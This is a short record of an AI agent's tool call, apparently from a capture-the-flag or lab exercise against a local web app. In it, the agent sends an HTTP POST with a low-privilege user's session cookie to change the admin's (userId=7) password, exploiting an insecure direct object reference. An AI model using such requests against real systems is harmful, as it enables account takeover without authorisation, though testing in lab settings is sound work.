# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 用testuser1会话IDOR改admin(userId=7)密码为Hacked123456","directly_call_identifier":"idor_change_admin_pw","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: PHPSESSID=05hfu50a6db14d8dtva2ribfcv","method":"POST","post-params":"oldPassword=NewTest123456\u0026newPassword=Hacked123456\u0026confirmPassword=Hacked123456\u0026userId=7","show-request":"yes","timeout":10,"url":"http://127.0.0.1:32857/api/change_password.php"},"identifier":"idor_change_admin_pw","next_movements":[{"id":"enum_userid_flag","op":"doing"}],"server_name":""}
```

